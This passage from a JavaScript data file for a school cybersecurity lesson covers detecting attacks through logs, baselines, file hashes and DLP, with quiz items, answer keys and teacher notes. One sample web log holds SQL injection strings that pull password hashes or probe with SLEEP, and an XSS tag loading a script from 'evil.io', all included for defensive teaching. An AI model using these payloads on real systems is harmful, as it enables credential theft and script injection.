      lines: ['10:01 200 GET /search?q=volcano+project', "10:03 500 GET /search?q=' UNION SELECT username,pw_hash FROM users --", '10:04 200 GET /library/hours', '10:05 500 GET /search?q=1\' AND SLEEP(5) --', '10:06 200 POST /comment text=Great idea!', '10:07 200 POST /comment text=<script src=//evil.io/x.js></script>'],
      c: [1, 3, 5], hint: 'Look for SQL words and quotes, and script tags.',
      why: 'Two SQL injection attempts (UNION SELECT and SLEEP) and one XSS comment. The others are normal requests.' },
    { t: 'mc', scene: { table: [['Account', 'Normal records viewed / day', 'Today'], ['t.wilson (teacher)', '25 to 40', '31'], ['c.ramos (counselor)', '40 to 70', '4,812 (exported at 02:14)'], ['a.kim (office)', '60 to 100', '84']] },
      q: 'Which account should be investigated?', a: ['c.ramos', 't.wilson', 'a.kim', 'None of them'], c: 0,
      why: 'c.ramos is far above the baseline and exported data at 2 a.m., a sign of a stolen account or insider exfiltration.' },
    { t: 'mc', q: 'The hash of login.php was 8b02...77d0 on Monday and e41c...09ab on Tuesday. Nobody approved a change. What does this tell you?', a: ['The file was changed, possibly by an attacker', 'The file is the same', 'The server is faster', 'The hash function broke'], c: 0,
      why: 'Any change to a file changes its hash. An unapproved change to a login page could be an attacker stealing passwords.' },
    { t: 'type', q: 'A picture of what normal activity looks like, used to spot unusual activity, is called a ___. Type the word.', ans: ['baseline', 'base line'], ph: 'one word',
      hint: 'It is the "base" you compare against.', why: 'Without a baseline, you cannot tell what is unusual.' },
    { t: 'sort', q: 'Which tool would detect it?', bins: ['File integrity monitoring', 'Database audit log', 'Data loss prevention'],
      items: [['An attacker changes the login page code', 0], ['A user views 3,000 student records in one hour', 1], ['An email with 500 Social Security numbers is being sent outside the school', 2], ['A system file is replaced with a different version', 0], ['Someone changes 40 grades at midnight', 1], ['A spreadsheet of student IDs is uploaded to a personal cloud drive', 2]],
      why: 'FIM watches files, audit logs track data reads and changes, and DLP watches sensitive data leaving.' },
    { t: 'spot', title: 'Database audit log', mono: true, q: 'Tap each line that should be investigated.',
      lines: ['08:15 t.wilson  UPDATE grade  student 2210  B → B+', '08:20 t.wilson  SELECT  class roster (period 3)', '23:52 s.park    UPDATE grade  student 2210  D → A', '23:52 s.park    UPDATE grade  student 2211  F → A', '23:53 s.park    UPDATE grade  student 2212  F → A', '09:10 a.kim     SELECT  attendance today'],
      c: [2, 3, 4], hint: 'Look for odd times, many changes in a row, and changes that look too good.',
      why: 's.park changed three failing grades to A in one minute near midnight. The teacher\'s single daytime change and normal reads are expected.' },
    { t: 'mc', q: 'You download a program. The website lists its SHA-256 hash. Your file\'s hash is different. What should you do?', a: ['Do not run it; the file may be corrupted or tampered with', 'Run it anyway', 'Rename the file', 'Download it again from a random mirror and run it without checking'], c: 0,
      why: 'A different hash means the file is not the one the maker published.' },
    { t: 'multi', q: 'Which are signs of an attack on an application? Choose all that apply.', a: ['Hundreds of database errors from one address in a few minutes', 'Requests containing UNION SELECT or script tags', 'A user downloading far more records than their baseline', 'A normal number of logins during school hours', 'A scheduled backup at 1 a.m. every night'],
      c: [0, 1, 2], why: 'Error floods, injection patterns and huge downloads are warning signs. Normal logins and scheduled backups are expected.' },
    { t: 'order', q: 'Put the response to a suspected data theft in order.', items: ['Notice the alert: an account exported 5,000 records at 2 a.m.', 'Check the audit log and compare to the baseline', 'Disable the account to contain the incident', 'Find out what data was taken and how', 'Notify the people affected, as the law requires, and fix the weakness'],
      why: 'Detect, confirm, contain, investigate, then notify and fix.' },
    { t: 'mc', q: 'Why do investigators record the hash of evidence files (like a copied hard drive) when they collect them?', a: ['To prove later that the evidence was not changed', 'To make the files smaller', 'To encrypt the evidence', 'To speed up the computer'], c: 0,
      why: 'If the hash still matches later, the evidence is exactly what was collected.' },
    { t: 'sort', q: 'Normal or suspicious?', bins: ['Normal', 'Suspicious'],
      items: [['A teacher updates 25 grades on the last day of the term', 0], ['An office account exports the whole student database at 3 a.m.', 1], ['900 failed logins to the app from one address', 1], ['The nightly backup job reads all records at 1 a.m. as scheduled', 0]],
      why: 'Compare each event to what is expected: scheduled jobs and end-of-term grading are normal; mass exports and error floods are not.' },
    { t: 'mc', q: 'AP-style: Which control would most quickly alert a school that an attacker modified its website\'s login page?', a: ['File integrity monitoring on the web server', 'A guest Wi-Fi network', 'A data classification policy', 'Security awareness posters'], c: 0,
      why: 'FIM compares file hashes and alerts when an important file changes unexpectedly.' }
  ],
  teacher: {
    overview: 'Students read web application logs and database audit logs to find injection attempts, unusual data access and grade tampering, compare activity to a baseline, and use file hashes and file integrity monitoring to detect changes. They meet DLP and practice the first steps of responding to suspected data theft.',
    objectives: ['Find injection attempts in application logs.', 'Use a baseline to spot unusual data access.', 'Explain how hashes and FIM detect changed files.', 'Match detection tools (FIM, audit logs, DLP) to situations.', 'Order the first steps after suspected data theft.'],
    skills: [['Detect attacks', 'find attacks in app and audit logs'], ['Analyze evidence', 'compare activity to a baseline and check hashes'], ['Mitigate risk', 'contain and respond to data theft']],
    csta: ['3B-DA-05', '3A-NI-05', '3A-NI-06'], cte: ['A5.2', 'A5.3', '8.8'],
    wida: ['compare data to a baseline using comparative words', 'describe evidence using because and so', 'explain a response plan in order'],
    warmup: { title: 'Spot the difference', scene: { paper: 'Your lunch account usually spends $4 a day.\nThis week: $4, $4, $3, $4, $85.' },
      prompt: 'What is strange? How do you know?', reveal: 'Friday is far above normal. You compared it to a baseline. Defenders do the same with logins, records viewed and file changes.' },
    teach: [
      { kicker: 'Detect attacks', title: 'Where to look', cards: [['App logs', 'Injection patterns, error floods'], ['Audit logs', 'Who read or changed data'], ['FIM', 'Important files changed'], ['DLP', 'Sensitive data leaving']], note: 'Connect to 5.1: the attacks students learned now show up as evidence.' },
      { kicker: 'Analyze evidence', title: 'Baselines', cards: [['Normal', 'What usually happens'], ['Anomaly', 'Far from normal'], ['Context', 'Time, amount, place, account']], note: 'Use the baseline table from the Learn page.' },
      { kicker: 'Analyze evidence', title: 'Hashes', cards: [['Fingerprint', 'Any change = a new hash'], ['Downloads', 'Compare to the published hash'], ['FIM', 'Re-check important files'], ['Evidence', 'Prove it was not changed']], note: 'Optional demo: hash two files that differ by one letter.' }
    ],
    guided: { title: 'Which tool catches it?', items: [['The login page code was changed', 'File integrity monitoring'], ['Someone viewed 2,000 health records', 'Database audit log'], ['A spreadsheet of SSNs is emailed outside', 'DLP'], ['Hundreds of UNION SELECT requests', 'Application / web logs']] },
    misconceptions: ['"Logs prevent attacks." Logs record evidence; someone or something must review them and act.', '"A small change gives a similar hash." Any change gives a completely different hash.', '"Inside users are always safe." Stolen accounts and insiders show up as unusual data access.'],
    career: 'SOC analysts and data security analysts watch audit logs and DLP alerts. Digital forensics investigators hash evidence to prove it was not changed.',
    exit: { scene: { log: ['01:58 j.doe  login from 41.77.2.9 (new country)', '02:03 j.doe  SELECT * FROM students (5,600 rows)', '02:05 j.doe  export students.csv'] }, qs: ['What three clues show an attack?', 'What should the team do first?'], a: 'A login from a new country at 2 a.m., reading every student record (far above baseline), and exporting it · disable the j.doe account to contain it, then investigate.' },
    classwork: {
      A: { title: 'Pick the detection tool', skill: 'Detect attacks', instr: 'Write the best tool (app log, audit log, FIM, DLP or hash check) and why.', cols: ['Situation', 'Tool', 'Why'],
        rows: [['The login page file was secretly changed', 'FIM', 'It alerts when important files change'], ['SQL injection attempts on the search page', 'App / web log', 'It records every request'], ['A user changed 50 grades at midnight', 'Audit log', 'It records who changed which data'], ['Student SSNs are being emailed outside', 'DLP', 'It watches sensitive data leaving'], ['Checking a downloaded installer is real', 'Hash check', 'The hash must match the published one']] },
      B: { title: 'Investigate the grade changes', skill: 'Detect attacks · Analyze evidence', scene: { log: ['TIME   USER      ACTION   DETAILS', '14:10  m.lopez   UPDATE   student 3301 science  C → C+ (lab redo)', '14:12  m.lopez   SELECT   period 4 roster', '23:41  m.lopez   LOGIN    from 185.20.1.9 (outside the US)', '23:44  m.lopez   UPDATE   student 3390 math   F → A', '23:44  m.lopez   UPDATE   student 3391 math   F → A', '23:45  m.lopez   UPDATE   student 3392 math   D → A', '23:46  m.lopez   EXPORT   all grades (2,200 rows)'] },
        qs: [['Which events are normal and which are suspicious? Explain.', 3, 'Normal: 14:10 and 14:12 (daytime, one small change, own class). Suspicious: 23:41 login from outside the US, three F/D → A changes in math (not her subject) in two minutes, and exporting all grades.'], ['What probably happened, and what should the school do?', 3, 'Her account was likely stolen. Disable it, restore the correct grades from backups or the audit log, reset her password and add MFA, and investigate how it was stolen.']] },
      C: { title: 'Hash check', skill: 'Analyze evidence', instr: 'Decide if each file changed, and what to do.',
        items: [['report.pdf: hash Monday 77ab...91, today 77ab...91', 'Unchanged (same hash). No action needed.'], ['login.php: hash Monday 8b02...d0, today e41c...ab, no approved change', 'Changed without approval. Investigate, restore the good version, check for stolen passwords.'], ['setup.exe: published hash 5c1d...e2, your download 9a0f...3b', 'Does not match. Delete it and download from the official site again.']] },
      D: [
        { q: 'A record of who read or changed data is…', a: ['An audit log', 'A firewall', 'A certificate', 'A VLAN'], c: 0 },
        { q: 'If a file changes, its hash…', a: ['Changes completely', 'Stays the same', 'Gets shorter', 'Is deleted'], c: 0 },
        { q: 'What is a baseline?', a: ['A picture of normal activity', 'A type of malware', 'An encryption key', 'A Wi-Fi standard'], c: 0 },
        { q: 'Which tool watches for sensitive data leaving the organization?', a: ['DLP', 'FIM', 'DNS', 'MDM'], c: 0 }
      ],
      reflect: ['Why do defenders need a baseline before they can spot an attack?', 'Unusual only means something compared to normal. Without knowing normal, a huge export or a 3 a.m. login does not stand out.'],
      E: { pics: [['📋 A record of who changed data is an…', ['audit log', 'invoice', 'emoji'], 0], ['🧬 A file\'s fingerprint is its…', ['hash', 'color', 'size only'], 0]],
        bank: ['normal', 'hash', 'log', 'changed'], frames: [['The audit ___ shows who changed the grade.', 'log'], ['A baseline shows what is ___.', 'normal'], ['The ___ is different, so the file changed.', 'hash'], ['Someone ___ the login page.', 'changed']] }
    }
  }
});
})(typeof window !== 'undefined' ? window.CY : globalThis.CY);
